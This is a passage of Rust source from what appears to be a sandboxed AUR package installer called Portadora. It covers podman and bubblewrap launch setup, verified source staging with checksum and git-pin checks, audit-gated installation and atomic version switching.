                        let ns = ent.file_name().to_string_lossy().to_string();
                        if ns.starts_with("renderD") {
                            let p = ent.path();
                            cmd.args(["--device", &format!("{}:{}", p.display(), p.display())]);
                        }
                    }
                }
            }
            if manifest.permissions.wayland {
                if let (Ok(xrd), Ok(wd)) = (
                    std::env::var("XDG_RUNTIME_DIR"),
                    std::env::var("WAYLAND_DISPLAY"),
                ) {
                    if let Some((sock, safe_wd)) = resolve_safe_runtime_socket(&xrd, &wd) {
                        cmd.arg("--mount").arg(format!(
                            "type=bind,src={},dst=/run/portadora/{safe_wd}",
                            sock.display()
                        ));
                        cmd.args([
                            "-e",
                            "XDG_RUNTIME_DIR=/run/portadora",
                            "-e",
                            &format!("WAYLAND_DISPLAY={safe_wd}"),
                        ]);
                    }
                }
            }
            if manifest.permissions.pipewire {
                if let Ok(xrd) = std::env::var("XDG_RUNTIME_DIR") {
                    if let Some((pw, _)) = resolve_safe_runtime_socket(&xrd, "pipewire-0") {
                        cmd.arg("--mount").arg(format!(
                            "type=bind,src={},dst=/run/portadora/pipewire-0",
                            pw.display()
                        ));
                        cmd.args(["-e", "XDG_RUNTIME_DIR=/run/portadora"]);
                    }
                }
            }
            if manifest.permissions.x11 {
                if let Ok(disp) = std::env::var("DISPLAY") {
                    if !disp.is_empty() && Path::new("/tmp/.X11-unix").is_dir() {
                        cmd.args([
                            "--mount",
                            "type=bind,src=/tmp/.X11-unix,dst=/tmp/.X11-unix,readonly",
                            "-e",
                            &format!("DISPLAY={disp}"),
                        ]);
                    }
                }
            }

            // Clear host env and restore safe minimal runtime vars for rootless `podman` helpers (`newuidmap`/`crun`/`slirp4netns`)
            cmd.env_clear();
            cmd.env("PATH", "/usr/local/bin:/usr/bin:/bin");
            if backend == PodmanStorageBackend::LiveIsoVfs {
                cmd.env("TMPDIR", "/tmp");
            }
            for keep in ["HOME", "USER", "XDG_RUNTIME_DIR"] {
                if let Ok(v) = std::env::var(keep) {
                    cmd.env(keep, v);
                }
            }
            for (k, v) in &secret_pairs.0 {
                cmd.env(k, v);
                cmd.args(["-e", k]);
            }
            cmd.arg(image_tag).arg(exec_cmd).args(passthrough_args);
            cmd.status().map_err(|e| {
                anyhow::anyhow!(
                    "Failed to run Arch OCI app '{}': {}",
                    clean,
                    redact_secret_values(&e.to_string(), &secret_vals_ref)
                )
            })
        }
        InstallStrategy::Unsupported => Err(anyhow::anyhow!(
            "Package '{clean}' has unsupported strategy"
        )),
    }
}

fn backend_from_record(rec: &PortadoraRecord) -> PodmanStorageBackend {
    match rec.oci_storage_backend.as_deref() {
        Some("live_iso_vfs") => PodmanStorageBackend::LiveIsoVfs,
        Some("fuse_overlayfs") => PodmanStorageBackend::FuseOverlayFs,
        Some("unavailable") => PodmanStorageBackend::Unavailable,
        _ => PodmanStorageBackend::NativeOverlay,
    }
}

fn extract_target_bin_from_launcher(launcher_path: Option<&Path>) -> Option<PathBuf> {
    let text = fs::read_to_string(launcher_path?).ok()?;
    for line in text.lines() {
        if let Some(rest) = line.strip_prefix("TARGET_BIN=") {
            let trimmed = rest.trim();
            if trimmed.len() >= 2 && trimmed.starts_with('\'') && trimmed.ends_with('\'') {
                let inner = trimmed[1..trimmed.len() - 1].replace("'\\''", "'");
                return Some(PathBuf::from(inner));
            }
        }
    }
    None
}

/// Generates an isolated sanitized `.desktop` entry (`portadora-<pkg>.desktop`).
pub fn generate_isolated_desktop_entry(ir: &PackageIr, launcher_path: &Path) -> Result<String> {
    let pkg = validate_pkg_name(&ir.pkgname).map_err(|e| anyhow::anyhow!(e))?;
    let name = sanitize_single_line(pkg, 64);
    let comment = if ir.pkgdesc.trim().is_empty() {
        format!("Portadora isolated application ({pkg})")
    } else {
        sanitize_single_line(&ir.pkgdesc, 140)
    };
    let exec_safe = sanitize_single_line(&launcher_path.display().to_string(), 512);
    Ok(format!(
        "[Desktop Entry]\nType=Application\nName={name} (Portadora)\nComment={comment}\nExec={exec_safe}\nIcon=application-x-executable\nTerminal=false\nCategories=Utility;\nStartupWMClass=portadora-{pkg}\nX-Portadora-Package={pkg}\n"
    ))
}

#[derive(Debug, Clone)]
pub struct InstallOptions {
    pub requested_strategy: RequestedStrategy,
    pub requested_profile: Option<ThreatProfilePreset>,
    pub allow_needs_review: bool,
    /// Optional explicit 64-hex `AuditFingerprint` digest binding this installation to an inspected audit revision.
    pub expected_audit_fingerprint: Option<String>,
    pub allow_live_ram: bool,
    /// Disable compiler cache (`ccache`/`sccache`) optimization in Arch OCI builds.
    pub no_cache: bool,
    pub local_snapshot_dir: Option<PathBuf>,
    pub quiet_stdout: bool,
}

impl Default for InstallOptions {
    fn default() -> Self {
        Self {
            requested_strategy: RequestedStrategy::Auto,
            requested_profile: None,
            allow_needs_review: false,
            expected_audit_fingerprint: None,
            allow_live_ram: false,
            no_cache: false,
            local_snapshot_dir: None,
            quiet_stdout: false,
        }
    }
}

/// Installs an audited AUR package into the Rootless CIL (`~/.local/share/portadora/`).
///
/// HARD GATES:
/// - Refuses `AuditVerdict::Rejected` unconditionally (Principle #6).
/// - Enforces Audit-to-Install Integrity Lock (`verify_audit_integrity_lock`), binding `--allow-needs-review`
///   and saved audit receipts to the exact recipe/commit/source/dep-map/profile SHA-256 fingerprint.
/// - Never silently falls back to a weaker strategy or weaker permission profile (Principle #1).
/// - Keeps currently active `current` symlink untouched until the new version passes every verification check (Principle #5).
pub fn install_audited_package(
    paths: &PortadoraPaths,
    report: &PortabilityReport,
    snapshot_dir: &Path,
    opts: &InstallOptions,
) -> Result<PortadoraRecord> {
    let pkg = validate_pkg_name(&report.ir.pkgname).map_err(|e| anyhow::anyhow!(e))?;
    let _ver = report
        .ir
        .validate_version_fields()
        .map_err(|e| anyhow::anyhow!(e))?;

    if report.verdict == AuditVerdict::Rejected || report.security.has_critical_veto {
        bail!(
            "Installation blocked by deterministic Security Engine: '{}' has verdict Rejected ({} critical finding(s))",
            pkg,
            report.security.critical_count
        );
    }

    let effective_profile = opts.requested_profile.unwrap_or(report.recommended_profile);
    let verified_fp = verify_audit_integrity_lock(
        paths,
        report,
        effective_profile,
        opts.expected_audit_fingerprint.as_deref(),
        opts.allow_needs_review,
    )?;

    let chosen_strategy = match opts.requested_strategy {
        RequestedStrategy::Auto => report.recommended_strategy,
        RequestedStrategy::Native => InstallStrategy::NativeIsolated,
        RequestedStrategy::ArchOci => InstallStrategy::ArchOciSandbox,
    };

    paths.ensure_dirs()?;
    let _lock = acquire_registry_lock(&paths.lock_path)?;

    match chosen_strategy {
        InstallStrategy::NativeIsolated => install_strategy_a_native(
            paths,
            report,
            snapshot_dir,
            opts.requested_profile,
            &verified_fp,
        ),
        InstallStrategy::ArchOciSandbox => install_strategy_b_arch_oci(
            paths,
            report,
            snapshot_dir,
            opts.allow_live_ram,
            opts.no_cache,
            opts.requested_profile,
            opts.quiet_stdout,
            &verified_fp,
        ),
        InstallStrategy::Unsupported => {
            bail!("No supported install strategy available for '{pkg}'")
        }
    }
}

fn is_non_executable_support_file(fname_lower: &str) -> bool {
    const META_EXTS: &[&str] = &[
        ".desktop",
        ".install",
        ".json",
        ".xml",
        ".png",
        ".svg",
        ".ico",
        ".protocol",
        ".service",
        ".socket",
        ".timer",
        ".txt",
        ".md",
        ".1",
        ".5",
        ".8",
        ".license",
        ".asc",
        ".sig",
        ".patch",
        ".diff",
        ".conf",
        ".toml",
        ".yaml",
        ".yml",
        ".css",
    ];
    META_EXTS.iter().any(|ext| fname_lower.ends_with(ext))
}

fn is_auxiliary_helper_binary(fname_lower: &str) -> bool {
    matches!(
        fname_lower,
        "chrome-sandbox"
            | "chrome_crashpad_handler"
            | "crashreporter"
            | "minidump-analyzer"
            | "pingsender"
            | "updater"
            | "glxtest"
            | "vaapitest"
            | "plugin-container"
            | "xdg-open"
            | "xdg-settings"
            | "ripgrep"
            | "rg"
    )
}

fn has_shebang(path: &Path) -> bool {
    let Ok(mut f) = fs::File::open(path) else {
        return false;
    };
    let mut magic = [0u8; 2];
    std::io::Read::read_exact(&mut f, &mut magic).is_ok() && &magic == b"#!"
}

pub(crate) struct StagedNativePayload {
    pub unpack_dir: PathBuf,
    pub primary_rel_exec: PathBuf,
    pub source_hashes: BTreeMap<String, String>,
    pub has_bundled_desktop: bool,
}

/// Downloads/copies declared sources, enforces strong checksums, stream-extracts via `tar_safe`/`.deb`,
/// discovers candidate executables, and verifies primary ELF64 ABI compatibility against the Fedora 45 host.
pub(crate) fn stage_and_discover_native_payload(
    paths: &PortadoraPaths,
    report: &PortabilityReport,
    snapshot_dir: &Path,
    stage_dir: &Path,
) -> Result<StagedNativePayload> {
    let ir = &report.ir;
    let pkg = validate_pkg_name(&ir.pkgname).map_err(|e| anyhow::anyhow!(e))?;

    if !ir.build_system.is_declarative_native_candidate() {
        bail!(
            "Strategy A Native Isolated only supports declarative prebuilt binaries/AppImages ({:?} requires --strategy arch-oci or `portadora emit-spec`)",
            ir.build_system
        );
    }

    let stage_unpack_dir = stage_dir.join("unpack");
    if stage_dir.exists() {
        fs::remove_dir_all(stage_dir)?;
    }
    fs::create_dir_all(&stage_unpack_dir)?;

    let mut source_hashes = BTreeMap::new();
    let mut seen_names: HashSet<String> = HashSet::new();
    let mut fetched_files: Vec<(PathBuf, bool)> = Vec::new();

    for (idx, src) in ir.sources.iter().enumerate() {
        let local_name = match resolve_safe_source_local_name(src, idx) {
            Ok(n) => n,
            Err(e) => {
                let _ = fs::remove_dir_all(stage_dir);
                return Err(e);
            }
        };
        if !seen_names.insert(local_name.clone()) {
            let _ = fs::remove_dir_all(stage_dir);
            bail!(
                "STAGE1_SOURCE_NAME_COLLISION: duplicate local source filename '{local_name}'"
            );
        }

        let (dest, is_remote) = if src.uri.starts_with("https://") {
            let dl_path = stage_dir.join(&local_name);
            curl_https_to_file_bounded(&src.uri, &dl_path, MAX_SOURCE_DOWNLOAD_BYTES, 300)?;
            (dl_path, true)
        } else if !src.uri.contains("://") {
            if src.uri.is_empty()
                || src.uri.starts_with('.')
                || src.uri.contains('/')
                || src.uri.contains('\\')
                || src.uri.contains("..")
                || src.uri.contains('\0')
            {
                let _ = fs::remove_dir_all(stage_dir);
                bail!("Unsafe local source filename in recipe: '{}'", src.uri);
            }
            let cand = snapshot_dir.join(&src.uri);
            let copy_dest = stage_dir.join(&local_name);
            if let Err(e) = copy_regular_nofollow(
                &cand,
                &copy_dest,
                MAX_SOURCE_DOWNLOAD_BYTES,
                "local native source file",
            ) {
                let _ = fs::remove_dir_all(stage_dir);
                return Err(e);
            }
            (copy_dest, false)
        } else {
            let _ = fs::remove_dir_all(stage_dir);
            bail!(
                "Native staging does not support source URI '{}' (use --strategy arch-oci)",
                src.uri
            );
        };

        let verified_digest = match verify_source_checksum(&dest, src.checksum_kind, &src.checksum) {
            Ok(d) => d,
            Err(e) => {
                let _ = fs::remove_dir_all(stage_dir);
                return Err(e);
            }
        };
        source_hashes.insert(local_name, verified_digest);
        fetched_files.push((dest, is_remote));
    }

    let mut payload_limits = ArchiveLimits::verified_payload();
    if paths.root_dir.starts_with("/tmp") {
        payload_limits.min_free_disk_bytes = 16 * 1024 * 1024;
    }

    let mut has_bundled_desktop = false;
    for (file, _is_remote) in &fetched_files {
        let fname = file
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or("")
            .to_ascii_lowercase();
        let res = if fname.ends_with(".tar.gz")
            || fname.ends_with(".tgz")
            || fname.ends_with(".tar.xz")
            || fname.ends_with(".txz")
            || fname.ends_with(".tar.zst")
            || fname.ends_with(".tzst")
            || fname.ends_with(".tar")
        {
            extract_tar_file_streaming(file, &stage_unpack_dir, payload_limits).map(|_| ())
        } else if fname.ends_with(".deb") {
            extract_deb_file_streaming(file, &stage_unpack_dir, payload_limits).map(|_| ())
        } else if fname.ends_with(".zip")
            || fname.ends_with(".rpm")
            || fname.ends_with(".7z")
            || fname.ends_with(".tar.bz2")
        {
            Err(anyhow::anyhow!(
                "Archive format '{}' is not directly unpacked by Native staging; retry with --strategy arch-oci",
                fname
            ))
        } else if is_non_executable_support_file(&fname) {
            if fname.ends_with(".desktop") {
                has_bundled_desktop = true;
            }
            let meta_out = stage_unpack_dir.join("share/portadora-meta");
            fs::create_dir_all(&meta_out)?;
            let target = meta_out.join(file.file_name().unwrap());
            fs::copy(file, &target)?;
            fs::set_permissions(&target, fs::Permissions::from_mode(0o644))?;
            Ok(())
        } else {
            let bin_out = stage_unpack_dir.join("bin");
            fs::create_dir_all(&bin_out)?;
            let target = bin_out.join(file.file_name().unwrap());
            fs::copy(file, &target)?;
            fs::set_permissions(&target, fs::Permissions::from_mode(0o755))?;
            Ok(())
        };

        if let Err(err) = res {
            let _ = fs::remove_dir_all(stage_dir);
            return Err(err);
        }
    }

    let host_libs = query_host_ldconfig_libs();
    let host_glibc = query_host_glibc_version();
    let mut bundled_libs = HashSet::new();
    let mut candidate_bins: Vec<PathBuf> = Vec::new();
    let meta_ignore_prefix = stage_unpack_dir.join("share/portadora-meta");

    for entry in WalkDir::new(&stage_unpack_dir)
        .follow_links(false)
        .into_iter()
        .flatten()
    {
        if !entry.file_type().is_file() {
            continue;
        }
        let p = entry.path();
        let name = p.file_name().and_then(|n| n.to_str()).unwrap_or("");
        let name_lower = name.to_ascii_lowercase();
        if name_lower.ends_with(".desktop") {
            has_bundled_desktop = true;
        }
        if p.starts_with(&meta_ignore_prefix) || is_non_executable_support_file(&name_lower) {
            continue;
        }
        if name_lower.contains(".so") {
            bundled_libs.insert(name.to_string());
            continue;
        }
        let is_elf = is_elf_file(p);
        let is_appimage = ir.build_system == BuildSystem::AppImage
            && name_lower.ends_with(".appimage");
        let is_exec_mode = entry
            .metadata()
            .map(|m| m.permissions().mode() & 0o100 != 0)
            .unwrap_or(false);
        let in_bin_dir = p
            .parent()
            .and_then(|par| par.file_name())
            .is_some_and(|d| d == "bin");
        if is_elf || is_appimage || ((in_bin_dir || is_exec_mode) && has_shebang(p)) {
            let _ = fs::set_permissions(p, fs::Permissions::from_mode(0o755));
            candidate_bins.push(p.to_path_buf());
        }
    }

    let base_cmd = pkg
        .strip_suffix("-bin")
        .or_else(|| pkg.strip_suffix("-appimage"))
        .unwrap_or(pkg);
    let stem_prefix = base_cmd.split('-').next().unwrap_or(base_cmd);

    candidate_bins.sort_by(|a, b| {
        let rank = |p: &Path| -> (u8, u8, u8, usize, String) {
            let fname = p.file_name().and_then(|n| n.to_str()).unwrap_or("");
            let fl = fname.to_ascii_lowercase();
            let aux_pen: u8 = if is_auxiliary_helper_binary(&fl) { 1 } else { 0 };
            let is_elf = is_elf_file(p);
            let name_match: u8 = if fl == base_cmd || fl == pkg {
                0
            } else if fl == format!("{base_cmd}_app")
                || fl.starts_with(&format!("{base_cmd}_"))
                || (stem_prefix.len() >= 3 && fl == stem_prefix)
            {
                1
            } else if !fl.ends_with(".sh") {
                2
            } else {
                3
            };
            let kind_rank: u8 = if is_elf { 0 } else { 1 };
            (
                aux_pen,
                name_match,
                kind_rank,
                p.components().count(),
                p.display().to_string(),
            )
        };
        rank(a).cmp(&rank(b))
    });

    if candidate_bins.is_empty() {
        let _ = fs::remove_dir_all(stage_dir);
        bail!(
            "Native staging found zero runnable executables inside verified sources for '{pkg}' (retry with --strategy arch-oci)"
        );
    }

    let primary_staged_bin = &candidate_bins[0];
    let mut elf_reports: Vec<ElfBinaryReport> = Vec::new();
    for bin in candidate_bins.iter().take(16) {
        if is_elf_file(bin) {
            if let Ok(rep) = inspect_elf_binary(bin, &host_libs, host_glibc.as_deref(), &bundled_libs)
            {
                elf_reports.push(rep);
            }
        }
    }
    if let Some(incompat) = elf_reports.iter().find(|r| {
        !r.abi_compatible && Path::new(&r.path) == primary_staged_bin.as_path()
    }) {
        let _ = fs::remove_dir_all(stage_dir);
        bail!(
            "ELF Runtime Discovery detected host ABI incompatibility for '{}': {} — retry with --strategy arch-oci",
            incompat.path,
            incompat.notes.join("; ")
        );
    }

    let primary_rel_exec = primary_staged_bin
        .strip_prefix(&stage_unpack_dir)
        .unwrap_or(primary_staged_bin)
        .to_path_buf();

    Ok(StagedNativePayload {
        unpack_dir: stage_unpack_dir,
        primary_rel_exec,
        source_hashes,
        has_bundled_desktop,
    })
}

fn install_strategy_a_native(
    paths: &PortadoraPaths,
    report: &PortabilityReport,
    snapshot_dir: &Path,
    requested_profile: Option<ThreatProfilePreset>,
    verified_fp: &AuditFingerprint,
) -> Result<PortadoraRecord> {
    let ir = &report.ir;
    let pkg = validate_pkg_name(&ir.pkgname).map_err(|e| anyhow::anyhow!(e))?;
    if !ir.build_system.is_declarative_native_candidate() {
        bail!(
            "Strategy A Native Isolated only supports declarative prebuilt binaries/AppImages ({:?} requires --strategy arch-oci or `portadora emit-spec`)",
            ir.build_system
        );
    }
    let ver = ir
        .validate_version_fields()
        .map_err(|e| anyhow::anyhow!(e))?;
    let app_dir = paths.apps_dir.join(pkg);
    let version_dir = app_dir.join("versions").join(&ver);
    let data_dir = app_dir.join("data");
    let stage_dir = app_dir.join("staging").join(&ver);

    let staged = stage_and_discover_native_payload(paths, report, snapshot_dir, &stage_dir)?;
    let stage_unpack_dir = staged.unpack_dir;
    let source_hashes = staged.source_hashes;
    let has_bundled_desktop = staged.has_bundled_desktop;
    let primary_rel_exec = staged.primary_rel_exec;

    // HARD P0 INVARIANT: Never silently escalate Threat Profile post-unpack (e.g. a bundled
    // `.desktop` file upgrading a `cli-strict`-audited package to `gui-standard`).
    if requested_profile.is_none() && has_bundled_desktop {
        let inferred_with_desktop =
            AppPermissionManifest::infer_for_package(ir, true).application.profile;
        if inferred_with_desktop != verified_fp.target_profile {
            let _ = fs::remove_dir_all(&stage_dir);
            let prof_cli = match inferred_with_desktop {
                ThreatProfilePreset::CliStrict => "cli-strict",
                ThreatProfilePreset::CliNet => "cli-net",
                ThreatProfilePreset::GuiStandard => "gui-standard",
                ThreatProfilePreset::Custom => "gui-standard",
            };
            bail!(
                "THREAT_PROFILE_ESCALATION_BLOCKED: unpacked payload for '{pkg}' contains a .desktop file suggesting '{prof_cli}', which exceeds audited profile '{:?}'. Re-audit and install explicitly with: portadora audit {pkg} --profile {prof_cli} && portadora install {pkg} --profile {prof_cli}",
                verified_fp.target_profile
            );
        }
    }

    // All verification checks passed -> create data dirs and promote `stage_unpack_dir` into `versions/<ver>` atomically!
    fs::create_dir_all(data_dir.join("home"))?;
    fs::create_dir_all(data_dir.join("config"))?;
    fs::create_dir_all(data_dir.join("share"))?;
    fs::create_dir_all(data_dir.join("cache"))?;
    fs::create_dir_all(app_dir.join("versions"))?;
    let previous_version = load_registry(paths)
        .ok()
        .and_then(|reg| reg.packages.get(pkg).map(|r| r.version.clone()))
        .filter(|prev| prev != &ver);

    if version_dir.exists() {
        let backup_old = app_dir.join("versions").join(format!(".{ver}.old"));
        let _ = fs::remove_dir_all(&backup_old);
        fs::rename(&version_dir, &backup_old)?;
        if let Err(e) = fs::rename(&stage_unpack_dir, &version_dir) {
            let _ = fs::rename(&backup_old, &version_dir);
            let _ = fs::remove_dir_all(&stage_dir);
            return Err(e.into());
        }
        let _ = fs::remove_dir_all(&backup_old);
    } else {
        fs::rename(&stage_unpack_dir, &version_dir)?;
    }

    // Persist per-app Capability Threat Profile (`permissions.toml`) strictly bound to `verified_fp.target_profile`
    let manifest_path = app_dir.join("permissions.toml");
    let manifest = AppPermissionManifest::from_preset(pkg, verified_fp.target_profile);
    save_permission_manifest(&manifest_path, &manifest)?;

    // Atomic `current` symlink switch (Principle #5: Immutable Versions)
    let current_link = app_dir.join("current");
    let tmp_link = app_dir.join(".current.tmp");
    let _ = fs::remove_file(&tmp_link);
    symlink(&version_dir, &tmp_link)?;
    fs::rename(&tmp_link, &current_link)?;

    // Generate hardened capability-enforced `--clearenv` bwrap launcher
    let stable_target = current_link.join(&primary_rel_exec);
    let launcher_path = paths.bin_dir.join(format!("portadora-{pkg}"));
    let script =
        generate_bwrap_wrapper_script(pkg, &stable_target, &app_dir, &data_dir, &manifest)?;
    atomic_write(&launcher_path, script.as_bytes())?;
    fs::set_permissions(&launcher_path, fs::Permissions::from_mode(0o755))?;
    let launchers = vec![launcher_path.display().to_string()];

    let desktop_path = paths.desktop_dir.join(format!("portadora-{pkg}.desktop"));
    let desktop_body = generate_isolated_desktop_entry(ir, &launcher_path)?;
    atomic_write(&desktop_path, desktop_body.as_bytes())?;
    let desktop_files = vec![desktop_path.display().to_string()];

    let _ = fs::remove_dir_all(&stage_dir);

    let mut fp = BuildFingerprint {
        source_commit: ir.aur_git_commit.clone(),
        pkgbuild_sha256: ir.pkgbuild_sha256.clone(),
        srcinfo_sha256: ir.srcinfo_sha256.clone(),
        install_hooks_sha256: ir.install_hooks_sha256.clone(),
        source_checksums: source_hashes.clone(),
        dependency_versions: BTreeMap::new(),
        compiler_version: None,
        toolchain_image_digest: None,
        build_flags: Vec::new(),
        patch_set: Vec::new(),
        target_arch: crate::ir::HOST_ARCH.to_string(),
        optimization_profile: OptimizationProfile::Generic,
        fingerprint_sha256: String::new(),
    };
    fp.recompute_digest();

    let record = PortadoraRecord {
        pkgname: pkg.to_string(),
        pkgbase: ir.pkgbase.clone(),
        version: ver,
        previous_version,
        strategy: InstallStrategy::NativeIsolated,
        compatibility_mode: InstallStrategy::NativeIsolated.compatibility_mode(),
        threat_profile: manifest.application.profile,
        permissions_manifest_path: Some(manifest_path.display().to_string()),
        install_root: version_dir.display().to_string(),
        current_link: current_link.display().to_string(),
        data_dir: data_dir.display().to_string(),
        launchers,
        desktop_files,
        pkgbuild_sha256: ir.pkgbuild_sha256.clone(),
        srcinfo_sha256: ir.srcinfo_sha256.clone(),
        aur_git_commit: ir.aur_git_commit.clone(),
        source_hashes,
        portability_score: report.score,
        verdict: report.verdict,
        installed_at: Utc::now().to_rfc3339(),
        oci_image: None,
        oci_base_digest: None,
        oci_image_digest: None,
        oci_storage_backend: None,
        live_iso_selinux_exception: false,
        build_fingerprint: Some(fp),
        audit_fingerprint: Some(verified_fp.fingerprint_sha256.clone()),
    };

    let mut reg = load_registry(paths)?;
    reg.packages.insert(pkg.to_string(), record.clone());
    save_registry(paths, &reg)?;
    Ok(record)
}

fn inspect_podman_image_field(
    backend: PodmanStorageBackend,
    image_ref: &str,
    template: &str,
) -> Option<String> {
    let mut cmd = Command::new("/usr/bin/podman");
    configure_podman_command(&mut cmd, backend).ok()?;
    let out = cmd
        .args(["image", "inspect", "--format", template, image_ref])
        .output()
        .ok()?;
    if !out.status.success() {
        return None;
    }
    let val = String::from_utf8_lossy(&out.stdout).trim().to_string();
    if val.is_empty() || val == "<no value>" {
        None
    } else {
        Some(val)
    }
}

/// Stages verified AUR sources on the host for Arch OCI Stage 1 (Network Permitted ONLY here,
/// never during Stage 2 `makepkg` execution). Rejects symlinks, duplicate filenames, invalid explicit
/// `dest::url` overrides, insecure schemes, unpinned/unverifiable git refs, and checksum drift.
fn acquire_verified_oci_sources(
    ir: &PackageIr,
    verified_recipe_dir: &Path,
    sources_dir: &Path,
) -> Result<BTreeMap<String, String>> {
    fs::create_dir_all(sources_dir)?;
    let mut source_hashes = BTreeMap::new();
    let mut seen_names: HashSet<String> = HashSet::new();
    for (idx, src) in ir.sources.iter().enumerate() {
        let raw_uri = src.uri.as_str();
        let local_name = resolve_safe_source_local_name(src, idx)?;
        if !seen_names.insert(local_name.clone()) {
            bail!(
                "STAGE1_SOURCE_NAME_COLLISION: duplicate local source filename '{local_name}'"
            );
        }

        if raw_uri.starts_with("https://") {
            let dest = sources_dir.join(&local_name);
            curl_https_to_file_bounded(raw_uri, &dest, MAX_SOURCE_DOWNLOAD_BYTES, 300)?;
            let digest = verify_source_checksum(&dest, src.checksum_kind, &src.checksum)?;
            fs::set_permissions(&dest, fs::Permissions::from_mode(0o444))?;
            source_hashes.insert(local_name, digest);
        } else if let Some(git_rest) = raw_uri.strip_prefix("git+https://") {
            let (without_frag, fragment) = match git_rest.split_once('#') {
                Some((u, f)) => (u, Some(f)),
                None => (git_rest, None),
            };
            let without_query = without_frag.split('?').next().unwrap_or(without_frag);
            if without_query.is_empty()
                || without_query.starts_with('-')
                || without_query
                    .chars()
                    .any(|c| c.is_whitespace() || c.is_control())
            {
                bail!("Stage 1 refuses unsafe git+https URL '{raw_uri}'");
            }
            // Validate `#commit=`/`#tag=`/`#branch=` fragment syntax BEFORE cloning over the network!
            let target_revspec = if let Some(raw_frag) = fragment {
                let clean_frag = raw_frag.split('?').next().unwrap_or(raw_frag);
                if let Some(commit) = clean_frag.strip_prefix("commit=") {
                    if commit.len() < 7
                        || commit.len() > 64
                        || !commit.bytes().all(|b| b.is_ascii_hexdigit())
                    {
                        bail!("Stage 1 refuses malformed git #commit= pin '{commit}'");
                    }
                    format!("{commit}^{{commit}}")
                } else if let Some(tag) = clean_frag.strip_prefix("tag=") {
                    if tag.is_empty()
                        || tag.len() > 128
                        || tag.starts_with('-')
                        || tag.contains("..")
                        || tag.chars().any(|c| c.is_whitespace() || c.is_control())
                    {
                        bail!("Stage 1 refuses unsafe git #tag= ref '{tag}'");
                    }
                    format!("refs/tags/{tag}^{{commit}}")
                } else if let Some(branch) = clean_frag.strip_prefix("branch=") {
                    if branch.is_empty()
                        || branch.len() > 128
                        || branch.starts_with('-')
                        || branch.contains("..")
                        || branch.chars().any(|c| c.is_whitespace() || c.is_control())
                    {
                        bail!("Stage 1 refuses unsafe git #branch= ref '{branch}'");
                    }
                    format!("refs/heads/{branch}^{{commit}}")
                } else if !clean_frag.is_empty() {
                    bail!("Stage 1 refuses unsupported git source fragment '#{clean_frag}'");
                } else {
                    "HEAD^{commit}".to_string()
                }
            } else {
                "HEAD^{commit}".to_string()
            };

            let clean_url = format!("https://{without_query}");
            let bare_dir = sources_dir.join(&local_name);
            let mut git_cmd = if Path::new("/usr/bin/timeout").is_file() {
                let mut c = Command::new("/usr/bin/timeout");
                c.args(["--kill-after=10", "120", "/usr/bin/git"]);
                c
            } else {
                Command::new("/usr/bin/git")
            };
            let st = git_cmd
                .env("GIT_TERMINAL_PROMPT", "0")
                .env("GIT_ASKPASS", "/bin/false")
                .env("GIT_ALLOW_PROTOCOL", "https")
                .args([
                    "-c",
                    "protocol.allow=never",
                    "-c",
                    "protocol.https.allow=always",
                    "-c",
                    "core.hooksPath=/dev/null",
                    "-c",
                    "core.fsmonitor=false",
                    "-c",
                    "submodule.recurse=false",
                    "clone",
                    "--mirror",
                    "--",
                    &clean_url,
                ])
                .arg(&bare_dir)
                .stdout(std::process::Stdio::null())
                .status()
                .context("Stage 1 failed to run /usr/bin/git clone --mirror")?;
            if !st.success() {
                bail!("Stage 1 git source acquisition failed for '{clean_url}' (status {st})");
            }

            let rev_out = Command::new("/usr/bin/git")
                .env("GIT_TERMINAL_PROMPT", "0")
                .arg("--git-dir")
                .arg(&bare_dir)
                .args(["rev-parse", "--verify", "--quiet", &target_revspec])
                .output()
                .context("Stage 1 failed to verify git mirror ref")?;
            if !rev_out.status.success() {
                bail!(
                    "Stage 1 git mirror for '{clean_url}' does not contain pinned ref '{target_revspec}'"
                );
            }
            let resolved_rev = String::from_utf8_lossy(&rev_out.stdout).trim().to_string();
            if resolved_rev.len() < 40 || !resolved_rev.bytes().all(|b| b.is_ascii_hexdigit()) {
                bail!(
                    "Stage 1 git rev-parse returned unexpected commit id '{resolved_rev}' for '{clean_url}'"
                );
            }
            source_hashes.insert(local_name, resolved_rev);
        } else if !raw_uri.contains("://") {
            if raw_uri.is_empty()
                || raw_uri.starts_with('.')
                || raw_uri.contains('/')
                || raw_uri.contains('\\')
                || raw_uri.contains("..")
                || raw_uri.contains('\0')
            {
                bail!("Unsafe local source filename in Arch OCI recipe: '{raw_uri}'");
            }
            let cand = verified_recipe_dir.join(raw_uri);
            let dest = sources_dir.join(&local_name);
            copy_regular_nofollow(
                &cand,
                &dest,
                MAX_SOURCE_DOWNLOAD_BYTES,
                "local Arch OCI source file",
            )?;
            let digest = verify_source_checksum(&dest, src.checksum_kind, &src.checksum)?;
            fs::set_permissions(&dest, fs::Permissions::from_mode(0o444))?;
            source_hashes.insert(local_name, digest);
        } else {
            bail!(
                "Stage 1 Arch OCI source acquisition refuses unsupported/insecure URI scheme '{}'",
                raw_uri
            );
        }
    }
    Ok(source_hashes)
}

fn run_podman_build_step(mut cmd: Command, quiet_stdout: bool, label: &str) -> Result<ExitStatus> {
    if quiet_stdout {
        let mut child = cmd
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::inherit())
            .spawn()
            .with_context(|| format!("failed to spawn /usr/bin/podman build ({label})"))?;
        let forwarder = child.stdout.take().map(|mut child_out| {
            std::thread::spawn(move || {
                let mut err_out = std::io::stderr();
                let _ = std::io::copy(&mut child_out, &mut err_out);
            })
        });
        let st = child
            .wait()
            .with_context(|| format!("failed waiting for /usr/bin/podman build ({label})"))?;
        if let Some(h) = forwarder {
            let _ = h.join();
        }
        Ok(st)
    } else {
        cmd.status()
            .with_context(|| format!("failed to run /usr/bin/podman build ({label})"))
    }
}

struct OciTempCleanupGuard {
    build_ctx: PathBuf,
    stage1_tag: Option<(PodmanStorageBackend, String)>,
}

impl Drop for OciTempCleanupGuard {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.build_ctx);
        if let Some((backend, ref tag)) = self.stage1_tag {
            let mut rmi = Command::new("/usr/bin/podman");
            if configure_podman_command(&mut rmi, backend).is_ok() {
                let _ = rmi
                    .args(["rmi", "-f", tag])
                    .stdout(std::process::Stdio::null())
                    .stderr(std::process::Stdio::null())
                    .status();
            }
        }
    }
}

/// Allowlist-stages ONLY cryptographically bound files (`PKGBUILD`, `.SRCINFO`, declared `.install` hooks,
/// and declared local `source=()` files) from `snapshot_dir` into `stage2_recipe` via `O_NOFOLLOW`, then
